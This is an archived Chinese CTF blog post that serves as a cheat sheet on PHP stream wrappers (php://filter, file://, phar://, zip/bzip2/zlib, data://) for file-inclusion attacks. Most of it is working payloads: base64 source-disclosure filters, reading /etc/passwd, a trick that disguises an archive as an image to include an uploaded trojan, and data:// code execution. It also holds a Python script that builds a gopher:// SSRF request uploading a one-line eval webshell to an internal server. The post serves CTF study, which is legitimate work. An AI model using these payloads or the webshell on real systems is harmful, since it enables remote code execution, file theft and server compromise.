---
title: php伪协议
author: ctf
blog_name: 书鱼
blog_url: https://ctf.org.cn/
source_url: https://ctf.org.cn/2019/12/03/%E4%B9%8B%E5%89%8D%E7%9A%84/php%E4%BC%AA%E5%8D%8F%E8%AE%AE
published_at: '2019-12-03'
archived_at: '2027-01-02'
category: 01-web-security
tags: []
summary: PHP.ini： php://filter：在allowurlfopen，allowurlinclude都关闭的情况下可以正常使用，主要用于读取源代码并进行base64编码输出。 payload如下： php://input：访问各个输入/输出流。CTF中经常使用filegetcontents获取php://input...
license: 版权归原作者所有
content_hash: sha256:0094a1e2001f7adb2a6cfa1990f4d64df3ea73dd9a13d676c97d720e9f107490
---

> **原文标题**：php伪协议
> **作者 / 博客**：ctf（[书鱼](https://ctf.org.cn/)）
> **原文链接**：<https://ctf.org.cn/2019/12/03/%E4%B9%8B%E5%89%8D%E7%9A%84/php%E4%BC%AA%E5%8D%8F%E8%AE%AE>
> **发布日期**：2019-12-03 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### php支持的伪协议

```
php:// — 访问各个输入/输出流（I/O streams）
file:// — 访问本地文件系统
phar:// — PHP 归档
zlib:// — 压缩流
data:// — 数据（RFC 2397）
http:// — 访问 HTTP(s) 网址
ftp:// — 访问 FTP(s) URLs
glob:// — 查找匹配的文件路径模式
ssh2:// — Secure Shell 2
rar:// — RAR
ogg:// — 音频流
expect:// — 处理交互式的流
```

![](./images/01.webp)

### 环境支持

PHP.ini：

```
allow_url_fopen ：on  默认开启  该选项为on便是激活了 URL 形式的 fopen 封装协议使得可以访问 URL 对象文件等。
allow_url_include：off  默认关闭，该选项为on便是允许 包含URL 对象文件等。
```

### 1.php://协议

```
php://filter
php://input
```

php://filter：在allow_url_fopen，allow_url_include都关闭的情况下可以正常使用，主要用于读取源代码并进行base64编码输出。
payload如下：

```
php://filter/read=convert.base64-encode/resource=upload.php
```

php://input：访问各个输入/输出流。CTF中经常使用file_get_contents获取php://input内容(POST)，需要开启allow_url_include，并且当enctype=”multipart/form-data”的时候 php://input是无效的。

### 2.file://协议

file://：用于访问本地文件系统，并且不受allow_url_fopen，allow_url_include影响，file://还经常和curl函数(SSRF)结合在一起。例子一，例子二
使用方法：

```
file:// [文件的绝对路径和文件名]
file:///etc/passwd
```

ssrf poc gopher

```
import urllib.parse

a = \
"""POST /index.php HTTP/1.1
Host: 127.0.0.2:8080
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:107.0) Gecko/20100101 Firefox/107.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Content-Type: multipart/form-data; boundary=---------------------------21311722966185605194227162997
Content-Length: 365
Connection: close
Upgrade-Insecure-Requests: 1

-----------------------------21311722966185605194227162997
Content-Disposition: form-data; name="upfile"; filename="cmd.png"
Content-Type: image/png

<?php @eval($_POST['cmd']);?>
-----------------------------21311722966185605194227162997
Content-Disposition: form-data; name="submit"

上传
-----------------------------21311722966185605194227162997--
"""

tmp = urllib.parse.quote(a)
b = tmp.replace('%0A','%0D%0A')
res = '_'+b
print("gopher://127.0.0.2:8080/"+res)
```

### 3.phar://协议

phar://：PHP 归档，常常跟文件包含，文件上传结合着考察。当文件上传仅仅校验mime类型与文件后缀，可以通过以下命令进行利用。例子一

```
nac.php(木马)->压缩->nac.zip->改后缀->nac.jpg->上传->phar://nac.jpg/nac.php
```

### 4.zlib://协议

```
zip://：在allow_url_fopen，allow_url_include都关闭的情况下可以正常使用，使用如下：

file.php?file=zip://[压缩文件绝对路径]#[压缩文件内的子文件名]
file.php?file=zip://nac.jpg#nac.php  其中get请求中#需要进行编码，即%23
```

bzip2://：在allow_url_fopen，allow_url_include都关闭的情况下可以正常使用，使用如下：

```
file.php?file=compress.bzip2://nac.bz2
file.php?file=compress.bzip2://./nac.jpg
file.php?file=compress.bzip2://D:/soft/phpStudy/WWW/file.jpg
```

zlib://：在allow_url_fopen，allow_url_include都关闭的情况下可以正常使用，使用如下：

```
file.php?file=compress.zlib://file.gz
file.php?file=compress.zlib://./nac.jpg
file.php?file=compress.zlib://D:/soft/phpStudy/WWW/file.jpg
```

### 5.data://协议

data://：需满足allow_url_fopen，allow_url_include同时开启才能使用，使用如下：

```
file.php?file=data://text/plain,<?php phpinfo()?>
file.php?file=data://text/plain;base64,PD9waHAgcGhwaW5mbygpPz4=
file.php?file=data:text/plain,<?php phpinfo()?>
file.php?file=data:text/plain;base64,PD9waHAgcGhwaW5mbygpPz4=
```

### 6.phar和zip

<https://kit4y.github.io/2020/01/04/phar-de-li-yong-zi-shi/>

### 参考

<https://www.freebuf.com/column/148886.html>
